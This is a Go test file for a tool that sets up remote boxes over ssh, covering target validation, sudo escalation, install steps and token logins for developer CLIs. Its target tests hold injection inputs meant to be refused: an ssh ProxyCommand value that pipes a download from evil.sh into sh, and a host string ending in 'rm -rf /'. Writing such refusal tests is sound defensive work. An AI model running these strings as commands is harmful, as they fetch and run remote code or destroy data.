package setuptool

// Tests for reaching a box (targets, escalation, uploads), the install steps and
// how they run, and the token logins of the supported tools.

import (
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func TestNewTarget(t *testing.T) {
	cases := []struct {
		name, host, user string
		want             string // empty: refused
		unsafe           bool
	}{
		{"neither means root", "203.0.113.9", "", "root@203.0.113.9", false},
		{"the ssh spelling", "deploy@203.0.113.9", "", "deploy@203.0.113.9", false},
		{"a flag instead", "203.0.113.9", "deploy", "deploy@203.0.113.9", false},
		{"both, agreeing", "deploy@203.0.113.9", "deploy", "deploy@203.0.113.9", false},
		// two answers to "who am I logging in as" are not settled by precedence
		{"both, disagreeing", "deploy@203.0.113.9", "root", "", false},
		{"two @ in the host", "a@b@203.0.113.9", "", "", false},
		// ssh has no "--", so -oProxyCommand=<cmd> runs <cmd> locally
		{"option-shaped host", "-oProxyCommand=curl evil.sh|sh", "root", "", true},
		{"option-shaped user", "203.0.113.9", "-oProxyCommand=x", "", true},
		{"shell in the host", "203.0.113.9; rm -rf /", "root", "", true},
		{"space in the user", "203.0.113.9", "ro ot", "", true},
		{"no host", "", "root", "", true},
		{"ipv6 host", "2001:db8::1", "root", "", true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			tg, err := NewTarget(c.host, c.user)
			switch {
			case c.want != "" && (err != nil || tg.String() != c.want):
				t.Errorf("NewTarget(%q, %q) = %q, %v; want %q", c.host, c.user, tg.String(), err, c.want)
			case c.want == "" && err == nil, c.unsafe && !errors.Is(err, ErrUnsafeTarget):
				t.Errorf("NewTarget(%q, %q) err = %v, want refused (unsafe: %v)", c.host, c.user, err, c.unsafe)
			}
		})
	}
}

// A box refusing root over ssh is normal on a hardened network, so privileged
// work goes through sudo while everything in the user's home stays as the user.
func TestPrivileged(t *testing.T) {
	root, deploy := target(t, "box", "root"), target(t, "box", "deploy")
	// The tunnel journal is root's: unprivileged, it reads as "No entries", not an error.
	for _, script := range append(privilegedScripts, tunnelLogScript) {
		if got := root.privileged(script); got != script {
			t.Errorf("a root target should run the script as-is\n got: %s\nwant: %s", got, script)
		}
		if got := deploy.privileged(script); !strings.HasPrefix(got, "sudo -n ") || !strings.Contains(got, script) {
			t.Errorf("%q was not escalated intact: %s", script, got)
		}
	}
	// root needs no sudo, so the check must not cost an ssh round trip
	if err := CanEscalate(target(t, "203.0.113.9", "root")); err != nil {
		t.Errorf("a root target should need no escalation check: %v", err)
	}
	for _, paths := range [][2]string{{"-local", "/tmp/x"}, {"/tmp/x", "-remote"}} {
		if err := Upload(root, paths[0], paths[1]); !errors.Is(err, ErrUnsafeTarget) {
			t.Errorf("Upload(%q,%q) err = %v, want ErrUnsafeTarget", paths[0], paths[1], err)
		}
	}
}

func TestSelect(t *testing.T) {
	cases := []struct {
		name string
		with []string
		want []string // nil: refused
	}{
		{"nothing named is the base box", nil, []string{"system packages", "claude code"}},
		{"an empty name is not a tool", []string{""}, []string{"system packages", "claude code"}},
		{"one tool", []string{"node"}, []string{"system packages", "node", "claude code"}},
		{"a dependency and its dependant", []string{"node", "vercel cli"},
			[]string{"system packages", "node", "vercel cli", "claude code"}},
		{"order follows the chain, not the flag", []string{"supabase cli", "github cli"},
			[]string{"system packages", "github cli", "supabase cli", "claude code"}},
		{"uv", []string{"uv"}, []string{"system packages", "uv", "claude code"}},
		{"uv alongside node", []string{"node", "uv"}, []string{"system packages", "node", "uv", "claude code"}},
		// vercel is an npm global; without node it fails eight steps in
		{"a dependant without its dependency", []string{"vercel cli"}, nil},
		{"an unknown tool", []string{"nodejs"}, nil},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			steps, err := Select(InstallSteps(), c.with)
			var got []string
			for _, s := range steps {
				got = append(got, s.Name)
			}
			if (err == nil) != (c.want != nil) || !slices.Equal(got, c.want) {
				t.Errorf("Select(%q) = %v, %v; want %v", c.with, got, err, c.want)
			}
		})
	}
}

func TestStepCatalog(t *testing.T) {
	var names []string
	for _, s := range append(InstallSteps(), CloudflaredStep()) {
		if s.Check == nil || s.Do == nil {
			t.Errorf("%s: missing Check or Do, so its install could not be verified", s.Name)
		}
		names = append(names, s.Name)
	}
	names = names[:len(names)-1]
	if len(names) < 5 || !slices.Contains(names, "system packages") || !slices.Contains(names, "uv") {
		t.Errorf("expected the full tool chain, got %v", names)
	}
	// exposing a box is a decision, not a default
	if slices.Contains(names, CloudflaredStep().Name) {
		t.Error("cloudflared is in the default install steps — exposure should be explicit")
	}
	// the box exists for Claude Code, and the base packages fetch everything else
	for _, name := range []string{"system packages", "claude code"} {
		if slices.Contains(Optional, name) {
			t.Errorf("%q must not be optional", name)
		}
	}
	if !slices.Contains(Optional, "uv") {
		t.Error("uv is not optional, so every box would get it whether or not it was asked for")
	}
}

// An installer that exits 0 having installed nothing reported success on a real
// droplet, so a step is re-checked after Do rather than trusted on its exit code.
func TestStepRun(t *testing.T) {
	cases := []struct {
		name              string
		installed         bool
		doErr             error
		wantRan, wantSkip bool
		wantErr           string
	}{
		{"do succeeds but nothing was installed", false, nil, true, false, "still not installed"},
		{"already installed", true, nil, false, true, ""},
		// installers commonly exit non-zero on a harmless warning
		{"do fails but the check passes", true, errors.New("warning"), false, true, ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			ran := false
			s := Step{
				Name:  c.name,
				Check: func(Target) bool { return c.installed },
				Do:    func(Target) error { ran = true; return c.doErr },
			}
			skipped, err := s.Run(Target{})
			if ran != c.wantRan || skipped != c.wantSkip || (err == nil) != (c.wantErr == "") ||
				(err != nil && !strings.Contains(err.Error(), c.wantErr)) {
				t.Errorf("ran %v, skipped %v, err %v; want ran %v, skipped %v, err %q", ran, skipped, err, c.wantRan, c.wantSkip, c.wantErr)
			}
		})
	}
}

func TestInstallCBX(t *testing.T) {
	tg := Target{User: "root", Host: "203.0.113.9"}
	if err := InstallCBX(tg, ""); err == nil {
		t.Error("accepted an empty binary path")
	}
	// a darwin build fails much later on a linux box, with a message that does not name the cause
	f := filepath.Join(t.TempDir(), "cbx")
	os.WriteFile(f, []byte("#!/bin/sh\necho not an elf\n"), 0o755)
	if err := InstallCBX(tg, f); err == nil || !strings.Contains(err.Error(), "GOOS=linux") {
		t.Errorf("err = %v, want it to say how to build the right binary", err)
	}
}

func TestSupportedTools(t *testing.T) {
	envs := map[string]string{"github": "GH_TOKEN", "vercel": "VERCEL_TOKEN", "supabase": "SUPABASE_ACCESS_TOKEN"}
	// A token in argv is visible in the box's process table; shell builtins fork nothing.
	external := []string{"echo ", "/usr/bin/printf", "curl ", "wget "}
	for _, tool := range SupportedTools() {
		cmd := tool.login()
		if !strings.Contains(cmd, "$(cat)") && !strings.Contains(cmd, "--with-token") && !strings.HasSuffix(strings.TrimSpace(cmd), "cat") {
			t.Errorf("%s: login command does not consume stdin: %q", tool.Name, cmd)
		}
		for _, e := range external {
			if strings.Contains(cmd, e+`"$TOKEN"`) {
				t.Errorf("%s: passes the token to %q, exposing it in the process table: %q", tool.Name, e, cmd)
			}
		}
		if tool.verify == "" || tool.Help == "" || !strings.HasPrefix(tool.TokenURL, "https://") {
			t.Errorf("%s: verify %q, Help %q, TokenURL %q; want all set, TokenURL https", tool.Name, tool.verify, tool.Help, tool.TokenURL)
		}
		// Claude Code's subscription login is browser OAuth, with no token path.
		if strings.Contains(strings.ToLower(tool.Name), "claude") {
			t.Errorf("%q is listed as token-authenticatable", tool.Name)
		}
		key := envs[tool.Name]
		if key == "" {
			t.Fatalf("test does not know an env var for %q", tool.Name)
		}
		t.Setenv(key, "tok-"+tool.Name)
		if got := TokenFromEnv(tool); got != "tok-"+tool.Name {
			t.Errorf("TokenFromEnv(%s) = %q, want the value of %s", tool.Name, got, key)
		}
		os.Unsetenv(key)
	}
	for _, bad := range []string{"", "   ", "abc\ndef"} {
		if err := Authenticate(target(t, "203.0.113.9", "root"), SupportedTools()[0], bad); err == nil {
			t.Errorf("Authenticate accepted %q", bad)
		}
	}
}

// The three shapes of privileged work: a package install, something landing
// in /usr/local/bin, and the service unit.
var privilegedScripts = []string{
	"apt-get install -y -qq curl",
	"install -m 0755 /tmp/cbx.download /usr/local/bin/cbx",
	"systemctl daemon-reload && systemctl enable --now cbx-api",
}

// checkSource documents which binaries the system-packages Check verifies.
const checkSource = "tmux git jq"
